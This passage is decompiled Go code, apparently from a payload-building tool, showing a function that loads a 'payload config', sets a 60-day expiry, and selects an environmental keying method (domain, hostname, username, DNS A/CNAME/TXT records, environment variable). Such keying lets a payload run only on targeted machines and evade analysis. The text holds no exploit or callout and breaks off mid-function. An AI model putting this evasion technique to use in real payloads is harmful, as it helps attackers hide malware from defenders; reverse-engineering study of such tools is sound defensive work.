  __int64 v234; // rbx
  unsigned __int32 v235; // r12d
  __int64 v236; // rdx
  __int64 v237; // rcx
  __int64 v238; // r9
  _BYTE *v239; // r8
  bool v240; // r12
  __int64 v241; // rcx
  __int64 v242; // rsi
  __int64 v243; // rax
  __int64 v244; // r8
  bool v245; // zf
  RTYPE *v246; // r8
  __int64 v247; // r9
  __int64 v248; // r10
  __int64 v249; // r11
  __int64 v250; // rdx
  __int64 v251; // rbx
  __int64 v252; // rsi
  __int64 v253; // rcx
  __int64 v254; // rax
  char v255; // bl
  __int64 v256; // rbx
  int v257; // eax
  int v258; // ebx
  int v259; // eax
  int v260; // ebx
  int v261; // eax
  int v262; // ebx
  int v263; // eax
  int v264; // ebx
  unsigned __int64 v265; // rbx
  __int64 v266; // rax
  __int64 v267; // rax
  __int64 v268; // rbx
  __int64 v269; // [rsp+10h] [rbp-980h]
  char v270; // [rsp+90h] [rbp-900h] BYREF
  unsigned __int8 v271; // [rsp+1DBh] [rbp-7B5h]
  char v272; // [rsp+1DCh] [rbp-7B4h]
  char v273; // [rsp+1DDh] [rbp-7B3h]
  unsigned __int8 v274; // [rsp+1DEh] [rbp-7B2h]
  char v275; // [rsp+1DFh] [rbp-7B1h]
  unsigned __int64 v276; // [rsp+1E0h] [rbp-7B0h]
  unsigned __int64 v277; // [rsp+1E8h] [rbp-7A8h]
  __int64 v278; // [rsp+1F0h] [rbp-7A0h]
  __int64 v279; // [rsp+1F8h] [rbp-798h]
  __int64 v280; // [rsp+200h] [rbp-790h]
  __int64 v281; // [rsp+208h] [rbp-788h]
  RTYPE *v282; // [rsp+210h] [rbp-780h]
  __int64 v283; // [rsp+218h] [rbp-778h]
  RTYPE *v284; // [rsp+220h] [rbp-770h]
  RTYPE *v285; // [rsp+228h] [rbp-768h]
  RTYPE *v286; // [rsp+230h] [rbp-760h]
  __int64 v287; // [rsp+238h] [rbp-758h]
  __int64 v288; // [rsp+240h] [rbp-750h]
  __int64 v289; // [rsp+248h] [rbp-748h]
  __int64 v290; // [rsp+250h] [rbp-740h]
  __int64 v291; // [rsp+258h] [rbp-738h]
  __int64 v292; // [rsp+260h] [rbp-730h]
  __int64 v293; // [rsp+268h] [rbp-728h]
  __int64 v294; // [rsp+270h] [rbp-720h]
  __int64 v295; // [rsp+278h] [rbp-718h]
  unsigned __int64 v296; // [rsp+280h] [rbp-710h]
  unsigned __int64 v297; // [rsp+288h] [rbp-708h]
  __int64 v298; // [rsp+290h] [rbp-700h]
  __int64 v299; // [rsp+298h] [rbp-6F8h]
  __int64 v300; // [rsp+2A0h] [rbp-6F0h]
  __int64 v301; // [rsp+2A8h] [rbp-6E8h]
  __int64 v302; // [rsp+2B0h] [rbp-6E0h]
  __int64 v303; // [rsp+2B8h] [rbp-6D8h]
  __int64 v304; // [rsp+2C0h] [rbp-6D0h]
  __int64 v305; // [rsp+2C8h] [rbp-6C8h]
  __int64 v306; // [rsp+2D0h] [rbp-6C0h]
  __int64 v307; // [rsp+2D8h] [rbp-6B8h]
  uint64 v308; // [rsp+2E0h] [rbp-6B0h]
  int64 v309; // [rsp+2E8h] [rbp-6A8h]
  unsigned __int64 v310; // [rsp+2F0h] [rbp-6A0h]
  __int64 v311; // [rsp+2F8h] [rbp-698h]
  __int64 v312; // [rsp+300h] [rbp-690h]
  __int64 v313; // [rsp+308h] [rbp-688h]
  __int64 v314; // [rsp+310h] [rbp-680h]
  unsigned __int64 v315; // [rsp+318h] [rbp-678h]
  __int64 v316; // [rsp+320h] [rbp-670h]
  __int64 v317; // [rsp+328h] [rbp-668h]
  __int64 v318; // [rsp+330h] [rbp-660h]
  __int64 v319; // [rsp+338h] [rbp-658h]
  int64 v320; // [rsp+340h] [rbp-650h]
  time.Time v321; // [rsp+348h] [rbp-648h] BYREF
  char v322[32]; // [rsp+370h] [rbp-620h] BYREF
  char v323[32]; // [rsp+390h] [rbp-600h] BYREF
  char v324[32]; // [rsp+3B0h] [rbp-5E0h] BYREF
  char v325[32]; // [rsp+3D0h] [rbp-5C0h] BYREF
  char v326[32]; // [rsp+3F0h] [rbp-5A0h] BYREF
  char v327; // [rsp+410h] [rbp-580h] BYREF
  char v328; // [rsp+430h] [rbp-560h] BYREF
  char v329; // [rsp+450h] [rbp-540h] BYREF
  char v330; // [rsp+470h] [rbp-520h] BYREF
  char v331; // [rsp+490h] [rbp-500h] BYREF
  char v332; // [rsp+4B0h] [rbp-4E0h] BYREF
  char v333; // [rsp+4D0h] [rbp-4C0h] BYREF
  char v334[32]; // [rsp+4F0h] [rbp-4A0h] BYREF
  char v335[32]; // [rsp+510h] [rbp-480h] BYREF
  const char *v336; // [rsp+530h] [rbp-460h]
  __int64 v337; // [rsp+538h] [rbp-458h]
  __int64 *v338; // [rsp+540h] [rbp-450h]
  __int64 v339; // [rsp+548h] [rbp-448h]
  __int64 v340; // [rsp+550h] [rbp-440h]
  __int64 v341; // [rsp+558h] [rbp-438h]
  __int64 v342; // [rsp+560h] [rbp-430h]
  _QWORD *v343; // [rsp+568h] [rbp-428h]
  __int64 v344; // [rsp+570h] [rbp-420h]
  void *v345; // [rsp+578h] [rbp-418h]
  __int64 v346; // [rsp+580h] [rbp-410h]
  __int64 v347; // [rsp+588h] [rbp-408h]
  __int64 v348; // [rsp+590h] [rbp-400h]
  RTYPE *v349; // [rsp+598h] [rbp-3F8h]
  __int64 v350; // [rsp+5A0h] [rbp-3F0h]
  __int64 v351; // [rsp+5A8h] [rbp-3E8h]
  void *v352; // [rsp+5B0h] [rbp-3E0h]
  __int64 v353; // [rsp+5B8h] [rbp-3D8h]
  __int64 v354; // [rsp+5C0h] [rbp-3D0h]
  __int64 v355; // [rsp+5C8h] [rbp-3C8h]
  __int64 v356; // [rsp+5D0h] [rbp-3C0h]
  time.Location *Location; // [rsp+5D8h] [rbp-3B8h]
  time.Location *v358; // [rsp+5E0h] [rbp-3B0h]
  __int64 v359; // [rsp+5E8h] [rbp-3A8h]
  __int64 v360; // [rsp+5F0h] [rbp-3A0h]
  void **v361; // [rsp+5F8h] [rbp-398h]
  __int64 v362; // [rsp+600h] [rbp-390h]
  uint8 *v363; // [rsp+608h] [rbp-388h]
  __int64 v364; // [rsp+610h] [rbp-380h]
  __int128 v365; // [rsp+618h] [rbp-378h]
  __int128 v366; // [rsp+628h] [rbp-368h]
  _QWORD v367[2]; // [rsp+638h] [rbp-358h] BYREF
  __int128 v368; // [rsp+648h] [rbp-348h] BYREF
  void *v369; // [rsp+658h] [rbp-338h]
  unsigned __int128 v370; // [rsp+660h] [rbp-330h]
  __int64 v371; // [rsp+670h] [rbp-320h]
  __int64 v372; // [rsp+678h] [rbp-318h]
  __int64 v373; // [rsp+680h] [rbp-310h]
  uint64 v374; // [rsp+688h] [rbp-308h]
  unsigned __int64 v375; // [rsp+690h] [rbp-300h]
  time.Location *v376; // [rsp+698h] [rbp-2F8h]
  _3__QWORDs v377; // [rsp+6A0h] [rbp-2F0h]
  _3__QWORDs v378; // [rsp+6B8h] [rbp-2D8h]
  __int64 v379[10]; // [rsp+6D0h] [rbp-2C0h] BYREF
  __int64 v380; // [rsp+720h] [rbp-270h]
  __int64 v381[10]; // [rsp+728h] [rbp-268h] BYREF
  _QWORD v382[12]; // [rsp+778h] [rbp-218h] BYREF
  __int64 v383; // [rsp+7D8h] [rbp-1B8h]
  _2__QWORDs v384[26]; // [rsp+7E0h] [rbp-1B0h] BYREF
  void (**v385)(void); // [rsp+980h] [rbp-10h]
  void *v387; // [rsp+A30h] [rbp+A0h]
  void *v388; // [rsp+A30h] [rbp+A0h]
  __int64 v389; // [rsp+A38h] [rbp+A8h]
  __int64 v390; // [rsp+A38h] [rbp+A8h]
  __int64 v391; // [rsp+A40h] [rbp+B0h]
  __int64 v392; // [rsp+A40h] [rbp+B0h]
  __int64 v393; // [rsp+A48h] [rbp+B8h]
  __int64 v394; // [rsp+A48h] [rbp+B8h]
  __int64 v395; // [rsp+A50h] [rbp+C0h]
  __int64 v396; // [rsp+A50h] [rbp+C0h]
  __int64 v397; // [rsp+A58h] [rbp+C8h]
  __int64 v398; // [rsp+A58h] [rbp+C8h]
  __int64 v399; // [rsp+A60h] [rbp+D0h]
  __int64 v400; // [rsp+A60h] [rbp+D0h]
  unsigned __int8 v401; // [rsp+A68h] [rbp+D8h]
  __int64 v402; // [rsp+A70h] [rbp+E0h]
  __int64 v403; // [rsp+A70h] [rbp+E0h]
  `[17]uint8` *`p_[17]uint8`; // 0:rax.8
  `[30]uint8` *`p_[30]uint8`; // 0:rax.8
  `struct { F uintptr; .autotmp_472 string }` *v406; // 0:rax.8
  `[30]uint8` *v407; // 0:rax.8
  `[26]uint8` *`p_[26]uint8`; // 0:rax.8
  _2__DWORDs v409; // 0:kr18_8.8
  _2__DWORDs v410; // 0:kr58_8.8
  string v411; // 0:rdi.16
  __QWORD__BYTE v412; // 0:kr20_16.16
  __QWORD__BYTE v413; // 0:kr70_16.16
  __QWORD__BYTE v414; // 0:krA0_16.16
  __QWORD__BYTE v415; // 0:krB0_16.16
  __QWORD__BYTE v416; // 0:krC0_16.16
  string v417; // 0:krD0_16.16
  __QWORD__BYTE v418; // 0:krE0_16.16
  __QWORD__BYTE v419; // 0:krF0_16.16
  __QWORD__BYTE v420; // 0:kr100_16.16
  __QWORD__BYTE v421; // 0:kr110_16.16
  __QWORD__BYTE v422; // 0:kr120_16.16
  __QWORD__BYTE v423; // 0:kr130_16.16
  __QWORD__BYTE v424; // 0:kr140_16.16
  __QWORD__BYTE v425; // 0:kr150_16.16
  __QWORD__BYTE v426; // 0:kr160_16.16
  __QWORD__BYTE v427; // 0:kr170_16.16
  __QWORD__BYTE v428; // 0:kr180_16.16
  __QWORD__BYTE v429; // 0:kr190_16.16
  __QWORD__BYTE v430; // 0:kr1A0_16.16
  __QWORD__BYTE v431; // 0:kr1B0_16.16
  _2__QWORDs v432; // 0:kr1E0_16.16
  __QWORD__BYTE v433; // 0:kr1F0_16.16
  __QWORD__BYTE v434; // 0:kr200_16.16
  __QWORD__BYTE v435; // 0:kr210_16.16
  __QWORD__BYTE v436; // 0:kr220_16.16
  __QWORD__BYTE v437; // 0:kr230_16.16
  __QWORD__BYTE v438; // 0:kr240_16.16
  __QWORD__BYTE v439; // 0:kr250_16.16
  __QWORD__BYTE v440; // 0:kr270_16.16
  __QWORD__BYTE v441; // 0:kr280_16.16
  __QWORD__BYTE v442; // 0:kr2A0_16.16
  __QWORD__BYTE v443; // 0:kr2B0_16.16
  __QWORD__BYTE v444; // 0:kr2C0_16.16
  __QWORD__BYTE v445; // 0:kr2D0_16.16
  __QWORD__BYTE v446; // 0:kr2E0_16.16
  __QWORD__BYTE v447; // 0:kr2F0_16.16
  __QWORD__BYTE v448; // 0:kr300_16.16
  __QWORD__BYTE v449; // 0:kr310_16.16
  __QWORD__BYTE v450; // 0:kr320_16.16
  __QWORD__BYTE v451; // 0:kr330_16.16
  __QWORD__BYTE v452; // 0:kr340_16.16
  __QWORD__BYTE v453; // 0:kr350_16.16
  __QWORD__BYTE v454; // 0:kr360_16.16
  __QWORD__BYTE v455; // 0:kr370_16.16
  __QWORD__BYTE v456; // 0:kr3A0_16.16
  __QWORD__BYTE v457; // 0:kr400_16.16
  _2__QWORDs v458; // 0:kr410_16.16
  _2__QWORDs v459; // 0:kr4A0_16.16
  _2__QWORDs v460; // 0:kr4B0_16.16
  _2__QWORDs v461; // 0:kr500_16.16
  _2__QWORDs v462; // 0:kr510_16.16
  _2__QWORDs v463; // 0:kr560_16.16
  _2__QWORDs v464; // 0:kr570_16.16
  _2__QWORDs v465; // 0:kr580_16.16
  _2__QWORDs v466; // 0:kr590_16.16
  _3__QWORDs v467; // 0:kr00_24.24
  _3__QWORDs v468; // 0:kr40_24.24
  _3__QWORDs v469; // 0:kr80_24.24
  _3__QWORDs v470; // 0:kr380_24.24
  _3__QWORDs v471; // 0:kr3C0_24.24
  _3__QWORDs v472; // 0:kr3E8_24.24
  _3__QWORDs v473; // 0:kr420_24.24
  _3__QWORDs v474; // 0:kr448_24.24
  _3__QWORDs v475; // 0:kr460_24.24
  _3__QWORDs v476; // 0:kr488_24.24
  _3__QWORDs v477; // 0:kr4C0_24.24
  _3__QWORDs v478; // 0:kr4E8_24.24
  _3__QWORDs v479; // 0:kr520_24.24
  _4__QWORDs All; // 0:kr1C0_32.32
  _4__QWORDs v481; // 0:kr540_32.32
  time.Time v482; // 0:rax.8,8:rbx.8,16:rcx.8
  _9__QWORDs__QWORD_x15 result; // 0:rax.8,8:rbx.8,16:rcx.8,24:rdi.48,72:^9B8.120

  while ( (unsigned __int64)&v270 <= *(_QWORD *)(v13 + 16) )
  {
    v388 = a1;
    v390 = a2;
    v392 = a3;
    v394 = a4;
    v396 = a5;
    v398 = a6;
    v400 = a7;
    v401 = a8;
    v403 = a9;
    runtime.morestack_noctxt();
    a1 = v388;
    a2 = v390;
    a3 = v392;
    a4 = v394;
    a5 = v396;
    a6 = v398;
    a7 = v400;
    a8 = v401;
    a9 = v403;
  }
  v385 = nullptr;
  v397 = a6;
  v395 = a5;
  v391 = a3;
  v399 = a7;
  v274 = a8;
  v402 = a9;
  v387 = a1;
  v393 = a4;
  v389 = a2;
  v275 = 0;
  v271 = 0;
  v369 = nullptr;
  v370 = 0;
  v366 = 0;
  v365 = 0;
  v276 = 0;
  Location = (time.Location *)time.LoadLocation("Local", 5);
  v467 = time.Now(Location);
  v475 = time.Time.Add(v467._0, v467._1, v467._2, 5184000000000000LL);
  v378 = v475;
  if ( v475._0 >= 0 )
    v14 = v475._1;
  else
    v14 = ((unsigned __int64)(2LL * v475._0) >> 31) + 0xDD7B17F80LL;
  v377 = v475;
  v15 = v14 - 0xE7791F700LL;
  v16 = Location;
  if ( Location == nullptr )
    runtime.gopanic(&RTYPE_string, &sTimeMissingLoc_0);
  if ( Location == (time.Location *)&off_B539E0 )
    v16 = nullptr;
  if ( v377._0 < 0 )
  {
    v377._1 = ((unsigned __int64)(2LL * v377._0) >> 31) + 0xDD7B17F80LL;
    v377._0 = v377._0 & 0x3FFFFFFF;
  }
  v277 = v15;
  v358 = v16;
  v377._2 = v16;
  v321.wall = v377._0;
  v320 = v377._1;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v412 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v387, v389);
  v255 = v412._1;
  v17 = *(RTYPE **)v412._0;
  v284 = *(RTYPE **)v412._0;
  v18 = *(_QWORD *)(v412._0 + 8LL);
  v340 = v18;
  v19 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v19 != 0 )
  {
    v272 = v412._1;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v19);
    v17 = v284;
    v255 = v272;
    v18 = v340;
  }
  if ( v255 == 0 )
  {
    runtime.concatstring2(v335, "cannot find payload config: ", 28, v387, v389);
    v468 = runtime.stringtoslicebyte(0);
    v271 = 0;
    v369 = (void *)v468._0;
    *(_QWORD *)&v370 = v468._1;
    v366 = 0;
    v365 = 0;
    *(_OWORD *)result._9 = 0;
    v276 = 0;
    result._9[2] = 0;
    *(_OWORD *)&result._9[3] = 0;
    *(_OWORD *)&result._9[5] = 0;
    result._9[7] = 0;
    result._9[8] = 0;
    *(_OWORD *)&result._9[9] = 0;
    *(_OWORD *)&result._9[11] = 0;
    *(_OWORD *)&result._9[13] = 0;
    result._8 = 0;
    result._0 = 0;
    result._4 = 0;
    result._1 = v468._0;
    result._5 = 0;
    result._6 = 0;
    result._2 = v468._1;
    result._7 = 0;
    result._3 = v468._2;
    return result;
  }
  v20 = v389;
  v21 = a11;
  v22 = a10;
  for ( i = 0; v21 > i; i = v33 + 1 )
  {
    v33 = i;
    v34 = 16 * i;
    v35 = *(_QWORD *)(v34 + v22 + 8);
    v36 = *(_QWORD *)(v34 + v22);
    if ( v20 == v35 )
    {
      v319 = v33;
      if ( (unsigned __int8)runtime.memequal(v36, v387, v35) != 0 )
      {
        runtime.concatstring2(v334, "recursive fallback profile: ", 28, v387, v389);
        v469 = runtime.stringtoslicebyte(0);
        v271 = 0;
        v369 = (void *)v469._0;
        v366 = 0;
        v365 = 0;
        *(_OWORD *)result._9 = 0;
        v276 = 0;
        result._9[2] = 0;
        *(_OWORD *)&result._9[3] = 0;
        *(_OWORD *)&result._9[5] = 0;
        result._9[7] = 0;
        result._9[8] = 0;
        *(_OWORD *)&result._9[9] = 0;
        *(_OWORD *)&result._9[11] = 0;
        *(_OWORD *)&result._9[13] = 0;
        result._8 = 0;
        result._0 = 0;
        result._1 = v469._0;
        result._4 = 0;
        result._7 = 0;
        result._6 = 0;
        result._5 = 0;
        result._3 = v469._2;
        result._2 = v469._1;
        return result;
      }
      v22 = a10;
      v17 = v284;
      v21 = a11;
      v18 = v340;
      v20 = v389;
      v33 = v319;
    }
  }
  v37 = v21 + 1;
  v38 = a12;
  if ( a12 < v37 )
  {
    v22 = runtime.growslice(1, &RTYPE_string);
    v17 = v284;
    v18 = v340;
    v20 = v389;
  }
  v39 = 16 * (v37 - 1);
  *(_QWORD *)(v22 + v39 + 8) = v20;
  if ( dword_B89DB0 != 0 )
  {
    v41 = runtime.gcWriteBarrier2();
    v40 = v387;
    *v41 = v387;
    v41[1] = *(void **)(v22 + v39);
  }
  else
  {
    v40 = v387;
  }
  v364 = v22;
  v319 = v37;
  v318 = v38;
  *(_QWORD *)(v22 + v39) = v40;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v17 = v284;
    v18 = v340;
    v40 = v387;
    v20 = v389;
  }
  if ( v17 != &`RTYPE_map[string]interface {}` )
    goto LABEL_446;
  v341 = v18;
  v413 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v18, "type", 4);
  if ( v413._1 == 0
    || (*(RTYPE **)v413._0 != &RTYPE_string
      ? (v43 = 0, v44 = 0)
      : (v42 = *(__int64 **)(v413._0 + 8LL), v43 = *v42, v44 = v42[1]),
        *(RTYPE **)v413._0 != &RTYPE_string) )
  {
    v40 = v387;
    v20 = v389;
LABEL_446:
    v234 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v234 != 0 )
    {
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v234);
      v40 = v387;
      v20 = v389;
    }
    runtime.concatstring2(&v321.ext, "payload config map error: ", 26, v40, v20);
    v472 = runtime.stringtoslicebyte(0);
    v271 = 0;
    v369 = (void *)v472._0;
    *(_QWORD *)&v370 = v472._1;
    v366 = 0;
    v365 = 0;
    *(_OWORD *)result._9 = 0;
    v276 = 0;
    result._9[2] = 0;
    *(_OWORD *)&result._9[3] = 0;
    *(_OWORD *)&result._9[5] = 0;
    result._9[7] = 0;
    result._9[8] = 0;
    *(_OWORD *)&result._9[9] = 0;
    *(_OWORD *)&result._9[11] = 0;
    *(_OWORD *)&result._9[13] = 0;
    result._8 = 0;
    result._0 = 0;
    result._1 = v472._0;
    result._4 = 0;
    result._5 = 0;
    result._6 = 0;
    result._2 = v472._1;
    result._7 = 0;
    result._3 = v472._2;
    return result;
  }
  v298 = v44;
  v353 = v43;
  v414 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "key_strategy_type", 17);
  v45 = *(RTYPE **)v414._0;
  if ( v414._1 == 0 )
  {
    v46 = 0;
    v47 = 0;
    v48 = 0;
    v49 = 0;
    v50 = 0;
    goto LABEL_114;
  }
  v338 = *(__int64 **)(v414._0 + 8LL);
  v282 = v45;
  v415 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "key_strategy_value", 18);
  if ( v415._1 == 0 )
  {
    v46 = 0;
    v47 = 0;
    v48 = 0;
    v50 = 0;
    v49 = 0;
    goto LABEL_114;
  }
  if ( v282 == &RTYPE_string )
  {
    v51 = *v338;
    v52 = v338[1];
  }
  else
  {
    v51 = 0;
    v52 = 0;
  }
  if ( *(RTYPE **)v415._0 == &RTYPE_string )
  {
    v53 = *(__int64 **)(v415._0 + 8LL);
    v54 = *v53;
    v55 = v53[1];
    v56 = v282 == &RTYPE_string;
  }
  else
  {
    v56 = v282 == &RTYPE_string;
    v55 = 0;
    v54 = 0;
  }
  if ( !v56 )
  {
    v46 = 0;
    v47 = 0;
    v48 = 0;
    v49 = 0;
    v50 = 0;
    goto LABEL_114;
  }
  if ( *(RTYPE **)v415._0 != &RTYPE_string )
  {
    v46 = 0;
    v47 = 0;
    v48 = 0;
    v49 = 0;
    v50 = 0;
    goto LABEL_114;
  }
  v311 = v55;
  v359 = v54;
  v287 = v52;
  v344 = v51;
  if ( v52 == 6 && *(_DWORD *)v51 == 1634561892 && *(_WORD *)(v51 + 4) == 28265 )
  {
    v57 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( v57 != 0 )
    {
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v57);
      LODWORD(v55) = v311;
      LODWORD(v54) = v359;
      LODWORD(v52) = v287;
      LODWORD(v51) = v344;
    }
    v58 = runtime.concatstring5(
            (unsigned int)&v333,
            (unsigned int)"Using keying method '",
            21,
            v51,
            v52,
            (unsigned int)&unk_90EFD8,
            1,
            v54,
            v55,
            (__int64)&unk_910A60,
            1);
    main.verbosity_logger(v58);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v46 = 0;
    v47 = v311;
    v50 = v359;
    v49 = 0;
    v48 = 1;
    goto LABEL_114;
  }
  if ( v52 == 8 )
  {
    if ( *(_QWORD *)v51 == 0x656D616E74736F68LL )
    {
      v59 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( v59 != 0 )
      {
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v59);
        LODWORD(v55) = v311;
        LODWORD(v54) = v359;
        LODWORD(v52) = v287;
        LODWORD(v51) = v344;
      }
      v60 = runtime.concatstring5(
              (unsigned int)&v332,
              (unsigned int)"Using keying method '",
              21,
              v51,
              v52,
              (unsigned int)&unk_90EFD8,
              1,
              v54,
              v55,
              (__int64)&unk_910A60,
              1);
      main.verbosity_logger(v60);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v46 = 0;
      v47 = v311;
      v49 = 0;
      v50 = v359;
      v48 = 2;
      goto LABEL_114;
    }
    if ( *(_QWORD *)v51 == 0x656D616E72657375LL )
    {
      v61 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( v61 != 0 )
      {
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v61);
        LODWORD(v55) = v311;
        LODWORD(v54) = v359;
        LODWORD(v52) = v287;
        LODWORD(v51) = v344;
      }
      v62 = runtime.concatstring5(
              (unsigned int)&v331,
              (unsigned int)"Using keying method '",
              21,
              v51,
              v52,
              (unsigned int)&unk_90EFD8,
              1,
              v54,
              v55,
              (__int64)&unk_910A60,
              1);
      main.verbosity_logger(v62);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v46 = 0;
      v47 = v311;
      v50 = v359;
      v49 = 0;
      v48 = 3;
      goto LABEL_114;
    }
  }
  if ( v52 == 14
    && *(_QWORD *)v51 == 0x6C616E7265747865LL
    && *(_DWORD *)(v51 + 8) == 1936614495
    && *(_WORD *)(v51 + 12) == 24927 )
  {
    v479 = strings.genSplit(v54, v55, &unk_90EFD8, 1, 0, -1);
    if ( v479._1 == 0 )
      runtime.panicIndex(0, 0, 0);
    v360 = *(_QWORD *)v479._0;
    v313 = *(_QWORD *)(v479._0 + 8LL);
    v462 = strings.Join(v479._0 + (((1LL - v479._2) >> 63) & 0x10uLL), v479._1 - 1LL, v479._2 - 1LL, &unk_90EFD8, 1);
    v263 = v462._0;
    v264 = v462._1;
    v359 = v462._0;
    v311 = v462._1;
    v63 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( v63 != 0 )
    {
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v63);
      v263 = v359;
      v264 = v311;
    }
    v64 = runtime.concatstring5(
            (unsigned int)&v330,
            (unsigned int)"Using keying method '",
            21,
            v344,
            v287,
            (unsigned int)&unk_90EFD8,
            1,
            v263,
            v264,
            (__int64)&unk_910A60,
            1);
    main.verbosity_logger(v64);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v48 = 4;
    v46 = v313;
    v49 = v360;
    v47 = v311;
    v50 = v359;
    goto LABEL_114;
  }
  if ( v52 != 18 )
    goto LABEL_81;
  if ( (unsigned __int8)runtime.memequal(v51, "external_dns_cname", 18) == 0 )
  {
    v55 = v311;
    v54 = v359;
    v52 = v287;
    v51 = v344;
LABEL_81:
    if ( v52 == 16 && *(_QWORD *)v51 == 0x6C616E7265747865LL && *(_QWORD *)(v51 + 8) == 0x7478745F736E645FLL )
    {
      v478 = strings.genSplit(v54, v55, &unk_90EFD8, 1, 0, -1);
      if ( v478._1 == 0 )
        runtime.panicIndex(0, 0, 0);
      v360 = *(_QWORD *)v478._0;
      v313 = *(_QWORD *)(v478._0 + 8LL);
      v461 = strings.Join(v478._0 + (((1LL - v478._2) >> 63) & 0x10uLL), v478._1 - 1LL, v478._2 - 1LL, &unk_90EFD8, 1);
      v261 = v461._0;
      v262 = v461._1;
      v359 = v461._0;
      v311 = v461._1;
      v65 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( v65 != 0 )
      {
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v65);
        v261 = v359;
        v262 = v311;
      }
      v66 = runtime.concatstring5(
              (unsigned int)&v328,
              (unsigned int)"Using keying method '",
              21,
              v344,
              v287,
              (unsigned int)&unk_90EFD8,
              1,
              v261,
              v262,
              (__int64)&unk_910A60,
              1);
      main.verbosity_logger(v66);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v48 = 6;
      v46 = v313;
      v49 = v360;
      v47 = v311;
      v50 = v359;
    }
    else if ( v52 == 7 && *(_DWORD *)v51 == 1601597029 && *(_WORD *)(v51 + 4) == 24950 && *(_BYTE *)(v51 + 6) == 114 )
    {
      v477 = strings.genSplit(v54, v55, &unk_90EFD8, 1, 0, -1);
      if ( v477._1 == 0 )
        runtime.panicIndex(0, 0, 0);
      v360 = *(_QWORD *)v477._0;
      v313 = *(_QWORD *)(v477._0 + 8LL);
      v460 = strings.Join(v477._0 + (((1LL - v477._2) >> 63) & 0x10uLL), v477._1 - 1LL, v477._2 - 1LL, &unk_90EFD8, 1);
      v259 = v460._0;
      v260 = v460._1;
      v359 = v460._0;
      v311 = v460._1;
      v67 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( v67 != 0 )
      {
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v67);
        v259 = v359;
        v260 = v311;
      }
      v68 = runtime.concatstring5(
              (unsigned int)&v327,
              (unsigned int)"Using keying method '",
              21,
              v344,
              v287,
              (unsigned int)&unk_90EFD8,
              1,
              v259,
              v260,
              (__int64)&unk_910A60,
              1);
      main.verbosity_logger(v68);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v48 = 7;
      v46 = v313;
      v49 = v360;
      v47 = v311;
      v50 = v359;
    }
    else
    {
      v69 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( v69 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v69);
      main.verbosity_logger("Using keying method 'default'");
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v48 = 0;
      v46 = 0;
      v49 = 0;
      v47 = v311;
      v50 = v359;
    }
    goto LABEL_114;
  }
  v476 = strings.genSplit(v359, v311, &unk_90EFD8, 1, 0, -1);
  if ( v476._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  v360 = *(_QWORD *)v476._0;
  v313 = *(_QWORD *)(v476._0 + 8LL);
  v459 = strings.Join(v476._0 + (((1LL - v476._2) >> 63) & 0x10uLL), v476._1 - 1LL, v476._2 - 1LL, &unk_90EFD8, 1);
  v257 = v459._0;
  v258 = v459._1;
  v359 = v459._0;
  v311 = v459._1;
  v70 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v70 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v70);
    v257 = v359;
    v258 = v311;
  }
  v71 = runtime.concatstring5(
          (unsigned int)&v329,
          (unsigned int)"Using keying method '",
          21,
          v344,
          v287,
          (unsigned int)&unk_90EFD8,
          1,
          v257,
          v258,
          (__int64)&unk_910A60,
          1);
  main.verbosity_logger(v71);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v46 = v313;
  v49 = v360;
  v48 = 5;
  v47 = v311;
  v50 = v359;
LABEL_114:
  v360 = v49;
  v313 = v46;
  v359 = v50;
